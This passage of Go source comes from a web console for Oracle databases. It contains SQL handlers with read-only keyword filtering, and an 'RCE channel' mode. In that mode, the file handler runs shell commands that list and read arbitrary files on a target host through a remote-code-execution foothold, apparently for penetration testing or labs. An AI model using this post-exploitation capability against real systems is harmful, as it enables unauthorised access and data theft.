					row["message"] = strings.TrimSpace(p[1])
				}
				out = append(out, row)
			}
			jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": out, "rce_mode": true, "note": "RCE 通道精简模式（最近 50 条）"})
			return
		default:
			out := make([]map[string]interface{}, 0, len(lines))
			for _, ln := range lines {
				p := strings.SplitN(ln, "|", 3)
				row := map[string]interface{}{"name": ln, "open_mode": "-", "restricted": "-", "open_time": "-"}
				if len(p) > 0 {
					row["name"] = strings.TrimSpace(p[0])
				}
				if len(p) > 1 {
					row["open_mode"] = strings.TrimSpace(p[1])
				}
				out = append(out, row)
			}
			jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": out, "rce_mode": true})
			return
		}
	}
	switch action {
	case "overview":
		jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "data": opsOverviewData(sess)})
	case "tablespaces":
		rs, err := opsQueryRowsTimeout(sess.db, 20*time.Second, opsTablespaceSQL)
		if err != nil {
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "查询表空间失败: " + normalizeOpsErr(err)})
			return
		}
		jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": rs})
	case "sessions":
		rs, err := opsQueryRowsTimeout(sess.db, 15*time.Second, opsSessionsSQL)
		if err != nil {
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "查询会话失败: " + normalizeOpsErr(err)})
			return
		}
		jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": rs})
	case "performance":
		errs := map[string]string{}
		top, e1 := opsQueryRowsTimeout(sess.db, 20*time.Second, opsTopSQLSQL)
		if e1 != nil {
			errs["top_sql"] = normalizeOpsErr(e1)
			top = []map[string]interface{}{}
		}
		waits, e2 := opsQueryRowsTimeout(sess.db, 15*time.Second, opsWaitSQL)
		if e2 != nil {
			errs["wait_events"] = normalizeOpsErr(e2)
			waits = []map[string]interface{}{}
		}
		resp := map[string]interface{}{"ok": true, "action": action, "top_sql": top, "wait_events": waits}
		if len(errs) > 0 {
			resp["errors"] = errs
		}
		jsonResponse(w, 200, resp)
	case "parameters":
		rs, err := opsQueryRowsTimeout(sess.db, 20*time.Second, opsParametersSQL)
		if err != nil {
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "查询参数失败: " + normalizeOpsErr(err)})
			return
		}
		jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": rs})
	case "alertlog":
		rs, err := opsQueryRowsTimeout(sess.db, 20*time.Second, opsAlertLogSQL)
		if err != nil {
			jsonResponse(w, 200, map[string]interface{}{
				"ok": false, "action": action,
				"error": "无法读取告警日志（当前账号可能无权限或该版本不提供 v$diag_alert_ext）: " + normalizeOpsErr(err),
			})
			return
		}
		jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": rs})
	case "pdbs":
		rs, err := opsQueryRowsTimeout(sess.db, 15*time.Second, opsPDBSQL)
		if err != nil {
			jsonResponse(w, 200, map[string]interface{}{
				"ok": false, "action": action,
				"error": "无法读取 PDB 信息（非 CDB 或权限不足）: " + normalizeOpsErr(err),
			})
			return
		}
		jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": rs})
	default:
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "未知运维操作: " + action})
	}
}

type opsSQLPlan struct {
	Query    string
	Keyword  string
	ReadOnly bool
	MaxRows  int
}

func opsSQLWord(c byte) bool {
	return c == '_' || c == '$' || c == '#' || (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')
}

// 注释必须保留词边界，不能拼接为另一关键字。
func opsNormalizeSQL(raw string) (string, []string, error) {
	if len(raw) > 20000 {
		return "", nil, fmt.Errorf("SQL 语句过长（最大 20000 字节）")
	}
	for i := 0; i < len(raw); i++ {
		if (raw[i] < 32 && raw[i] != '\t' && raw[i] != '\r' && raw[i] != '\n') || raw[i] == 127 {
			return "", nil, fmt.Errorf("SQL 包含非法控制字符")
		}
	}
	var b strings.Builder
	var tokens []string
	lastSpace, ended, depth := false, false, 0
	space := func() {
		if b.Len() > 0 && !lastSpace {
			b.WriteByte(' ')
			lastSpace = true
		}
	}
	write := func(s string) {
		b.WriteString(s)
		lastSpace = false
	}
	for i := 0; i < len(raw); {
		c := raw[i]
		if c == ' ' || c == '\t' || c == '\r' || c == '\n' {
			space()
			i++
			continue
		}
		if i+1 < len(raw) && raw[i:i+2] == "--" {
			space()
			i += 2
			for i < len(raw) && raw[i] != '\n' && raw[i] != '\r' {
				i++
			}
			continue
		}
		if i+1 < len(raw) && raw[i:i+2] == "/*" {
			end := strings.Index(raw[i+2:], "*/")
			if end < 0 {
				return "", nil, fmt.Errorf("SQL 注释未闭合")
			}
			space()
			i += end + 4
			continue
		}
		if ended {
			return "", nil, fmt.Errorf("一次仅支持执行一条 SQL 语句，仅允许一个末尾分号")
		}
		if c == ';' {
			ended = true
			i++
			continue
		}
		if c == '\'' || c == '"' {
			start := i
			i++
			closed := false
			for i < len(raw) {
				if raw[i] == c {
					i++
					if i < len(raw) && raw[i] == c {
						i++
						continue
					}
					closed = true
					break
				}
				i++
			}
			if !closed {
				return "", nil, fmt.Errorf("SQL 引号未闭合")
			}
			if c == '"' && strings.EqualFold(raw[start+1:i-1], "NEXTVAL") {
				tokens = append(tokens, "NEXTVAL")
			}
			write(raw[start:i])
			continue
		}
		if opsSQLWord(c) {
			start := i
			for i < len(raw) && opsSQLWord(raw[i]) {
				i++
			}
			word := strings.ToUpper(raw[start:i])
			// Oracle alternative quoting must not expose literal text as SQL tokens.
			if (word == "Q" || word == "NQ") && i+1 < len(raw) && raw[i] == '\'' {
				delim := raw[i+1]
				switch delim {
				case '[':
					delim = ']'
				case '{':
					delim = '}'
				case '(':
					delim = ')'
				case '<':
					delim = '>'
				}
				end := strings.Index(raw[i+2:], string([]byte{delim, '\''}))
				if end < 0 {
					return "", nil, fmt.Errorf("SQL 替代引号未闭合")
				}
				i += end + 4
				write(raw[start:i])
				continue
			}
			tokens = append(tokens, word)
			write(raw[start:i])
			continue
		}
		if c == '(' {
			depth++
		} else if c == ')' {
			depth--
			if depth < 0 {
				return "", nil, fmt.Errorf("SQL 括号不匹配")
			}
		}
		write(raw[i : i+1])
		i++
	}
	if depth != 0 {
		return "", nil, fmt.Errorf("SQL 括号不匹配")
	}
	query := strings.TrimSpace(b.String())
	if query == "" || len(tokens) == 0 {
		return "", nil, fmt.Errorf("请输入可识别的 SQL 语句")
	}
	return query, tokens, nil
}

func opsPrepareSQL(raw, mode string, allowWrite bool, maxRows int) (opsSQLPlan, error) {
	query, tokens, err := opsNormalizeSQL(raw)
	if err != nil {
		return opsSQLPlan{}, err
	}
	keyword := tokens[0]
	readOnly := keyword == "SELECT" || keyword == "WITH"
	hasSelect := false
	for _, token := range tokens {
		if token == "SELECT" {
			hasSelect = true
		}
		// EXPLAIN 会写 PLAN_TABLE，SELECT/WITH 也可能包含写操作。
		switch token {
		case "INSERT", "UPDATE", "DELETE", "MERGE", "CREATE", "ALTER", "DROP", "TRUNCATE",
			"GRANT", "REVOKE", "BEGIN", "DECLARE", "EXEC", "EXECUTE", "CALL", "COMMIT",
			"ROLLBACK", "SAVEPOINT", "EXPLAIN", "LOCK", "INTO", "FUNCTION", "PROCEDURE",
			"ANALYZE", "AUDIT", "NOAUDIT", "FLASHBACK", "PURGE", "RENAME", "COMMENT", "NEXTVAL":
			readOnly = false
		}
	}
	readOnly = readOnly && hasSelect
	isRCE := strings.EqualFold(strings.TrimSpace(mode), "rce")
	if isRCE && !readOnly {
		return opsSQLPlan{}, fmt.Errorf("RCE 通道仅允许只读 SELECT / WITH 查询，禁止写 SQL；allow_write 不适用于 RCE")
	}
	if !readOnly && !allowWrite {
		return opsSQLPlan{}, fmt.Errorf("当前为只读模式：仅允许 SELECT / WITH 查询；DDL/DML/EXPLAIN 需显式开启「允许写操作」")
	}
	if isRCE && strings.ContainsAny(query, "\r\n&") {
		return opsSQLPlan{}, fmt.Errorf("RCE 通道不支持多行字面量或 SQLPlus 替换变量")
	}
	return opsSQLPlan{Query: query, Keyword: keyword, ReadOnly: readOnly, MaxRows: opsNormalizeMaxRows(maxRows)}, nil
}

func handleOpsSQL(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		SessionID  string `json:"session_id"`
		SQL        string `json:"sql"`
		AllowWrite bool   `json:"allow_write"`
		MaxRows    int    `json:"max_rows"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	sess, ok := opsGetSession(req.SessionID)
	if !ok {
		jsonResponse(w, 404, map[string]interface{}{"ok": false, "error": "连接会话不存在或已断开，请重新连接"})
		return
	}
	plan, err := opsPrepareSQL(req.SQL, sess.Mode, req.AllowWrite, req.MaxRows)
	if err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": normalizeOpsErr(err)})
		return
	}
	query, keyword, readOnly, maxRows := plan.Query, plan.Keyword, plan.ReadOnly, plan.MaxRows
	start := time.Now()
	if opsIsRCE(sess) {
		result, e := opsRCEQueryLimited(r.Context(), sess, query, maxRows)
		if e != nil {
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "RCE 通道执行失败: " + normalizeOpsErr(e), "elapsed_ms": time.Since(start).Milliseconds()})
			return
		}
		cols := result.Columns
		arr := make([][]interface{}, 0, len(result.Rows))
		for _, row := range result.Rows {
			values := make([]interface{}, 0, len(cols))
			for _, c := range cols {
				values = append(values, row[c])
			}
			arr = append(arr, values)
		}
		jsonResponse(w, 200, map[string]interface{}{
			"ok": true, "kind": "query", "keyword": keyword, "sql": query, "columns": cols, "rows": arr,
			"row_count": len(arr), "rce_mode": true, "truncated": result.Truncated,
			"elapsed_ms": time.Since(start).Milliseconds(),
		})
		return
	}
	if sess.db == nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "数据库连接不可用，请重新连接"})
		return
	}
	if readOnly {
		ctx, cancel := context.WithTimeout(r.Context(), 25*time.Second)
		rs, err := sess.db.QueryContext(ctx, query)
		if err != nil {
			cancel()
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "执行失败: " + normalizeOpsErr(err), "elapsed_ms": time.Since(start).Milliseconds()})
			return
		}
		cols, cerr := rs.Columns()
		if cerr != nil {
			_ = rs.Close()
			cancel()
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "获取结果列失败: " + normalizeOpsErr(cerr)})
			return
		}
		rows := make([][]interface{}, 0, 32)
		truncated := false
		for rs.Next() {
			if len(rows) >= maxRows {
				truncated = true
				break
			}
			vals := make([]interface{}, len(cols))
			ptrs := make([]interface{}, len(cols))
			for i := range vals {
				ptrs[i] = &vals[i]
			}
			if e := rs.Scan(ptrs...); e != nil {
				_ = rs.Close()
				cancel()
				jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "扫描结果失败: " + normalizeOpsErr(e)})
				return
			}
			row := make([]interface{}, len(cols))
			for i := range vals {
				row[i] = normalizeDBValue(vals[i])
			}
			rows = append(rows, row)
		}
		rerr := rs.Err()
		_ = rs.Close()
		cancel()
		if rerr != nil {
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "读取结果失败: " + normalizeOpsErr(rerr), "elapsed_ms": time.Since(start).Milliseconds()})
			return
		}
		jsonResponse(w, 200, map[string]interface{}{
			"ok": true, "kind": "query", "keyword": keyword, "sql": query,
			"columns": cols, "rows": rows, "row_count": len(rows), "truncated": truncated,
			"elapsed_ms": time.Since(start).Milliseconds(),
		})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 25*time.Second)
	res, err := sess.db.ExecContext(ctx, query)
	cancel()
	elapsed := time.Since(start).Milliseconds()
	if err != nil {
		jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "执行失败: " + normalizeOpsErr(err), "elapsed_ms": elapsed})
		return
	}
	affected, _ := res.RowsAffected()
	msg := "执行成功（已自动提交）"
	if affected > 0 {
		msg = fmt.Sprintf("执行成功（已自动提交，影响行数 %d）", affected)
	}
	jsonResponse(w, 200, map[string]interface{}{
		"ok": true, "kind": "exec", "keyword": keyword, "sql": query,
		"rows_affected": affected, "message": msg, "elapsed_ms": elapsed,
	})
}

func shellPathArg(p string) string {
	var b strings.Builder
	b.WriteByte('"')
	for i := 0; i < len(p); i++ {
		c := p[i]
		if c == '"' || c == '`' || c == '\\' {
			b.WriteByte('\\')
			b.WriteByte(c)
			continue
		}
		if c == '$' {
			j := i + 1
			if j < len(p) && p[j] == '{' {
				j++
			}
			start := j
			for j < len(p) {
				ch := p[j]
				if ch == '_' || (ch >= 'A' && ch <= 'Z') || (ch >= 'a' && ch <= 'z') || (j > start && ch >= '0' && ch <= '9') {
					j++
					continue
				}
				break
			}
			if j > start && !(i+1 < len(p) && p[i+1] == '{') {
				b.WriteString(p[i:j])
				i = j - 1
				continue
			}
			if j > start && i+1 < len(p) && p[i+1] == '{' && j < len(p) && p[j] == '}' {
				b.WriteString(p[i : j+1])
				i = j
				continue
			}
			b.WriteString(`\$`)
			continue
		}
		b.WriteByte(c)
	}
	b.WriteByte('"')
	return b.String()
}

func handleOpsFiles(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		SessionID string `json:"session_id"`
		Action    string `json:"action"`
		Path      string `json:"path"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	sess, ok := opsGetSession(req.SessionID)
	if !ok || !opsIsRCE(sess) {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "文件管理仅适用于 RCE 通道连接"})
		return
	}
	if len(req.Path) > 4096 {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "路径过长（最大 4096 字节）"})
		return
	}
	for i := 0; i < len(req.Path); i++ {
		if req.Path[i] < 32 || req.Path[i] == 127 || req.Path[i] == ';' {
			jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "路径包含非法字符"})
			return
		}
	}
	path := strings.TrimSpace(req.Path)
	if path == "" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请填写路径"})
		return
	}
	// 双引号包裹并转义危险字符；仅允许 $VAR / ${VAR} 形式的环境变量展开
	arg := shellPathArg(path)
	prelude := ". /tmp/v;"
	cmd := ""
	switch strings.ToLower(strings.TrimSpace(req.Action)) {
	case "list":
		cmd = prelude + "ls -la -- " + arg
	case "read":
		cmd = prelude + "head -c 200000 -- " + arg
	default:
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "未知文件操作"})
		return
	}
	host, port, _, err := parseVerifyTarget(sess.Target, sess.Service)
	if err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": normalizeOpsErr(err)})
		return
	}
	useLocal := sess.CallbackURL == "" && (host == "127.0.0.1" || host == "localhost" || host == "::1") && detectLab().Online
	raw, err := opsRunTargetCommand(r.Context(), host, port, sess.Service, cmd, 64, 100*time.Millisecond, 5*time.Second, useLocal, sess.CallbackURL)
	if err != nil {
		jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "文件操作失败: " + normalizeOpsErr(err)})
		return
	}
	out, exitCode := parseWrappedOutput(raw)
	if err := opsCheckExitCode(exitCode); err != nil {
		jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "文件操作失败: " + normalizeOpsErr(err)})
		return
	}
	jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": req.Action, "path": path, "content": out})
}

func handleOpsKill(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		SessionID string `json:"session_id"`
		SID       int    `json:"sid"`
		Serial    int    `json:"serial"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	sess, ok := opsGetSession(req.SessionID)
	if !ok {
		jsonResponse(w, 404, map[string]interface{}{"ok": false, "error": "连接会话不存在或已断开，请重新连接"})
		return
	}
	if opsIsRCE(sess) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "RCE 通道禁止终止数据库会话，请使用原生凭据连接"})
		return
	}
	if sess.db == nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "终止会话需要有效数据库连接，请重新连接"})
		return
	}
	if req.SID <= 0 || req.Serial <= 0 || req.SID > 100000000 || req.Serial > 100000000 {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "无效的 SID / SERIAL# 参数"})
		return
	}
	query := fmt.Sprintf("ALTER SYSTEM KILL SESSION '%d,%d' IMMEDIATE", req.SID, req.Serial)
	ctx, cancel := context.WithTimeout(r.Context(), 12*time.Second)
	_, err := sess.db.ExecContext(ctx, query)
	cancel()
	if err != nil {
		jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "终止会话失败: " + normalizeOpsErr(err)})
		return
	}
	jsonResponse(w, 200, map[string]interface{}{
		"ok": true, "sql": query,
		"message": fmt.Sprintf("已提交终止会话 SID=%d, SERIAL#=%d（IMMEDIATE）", req.SID, req.Serial),
	})
}
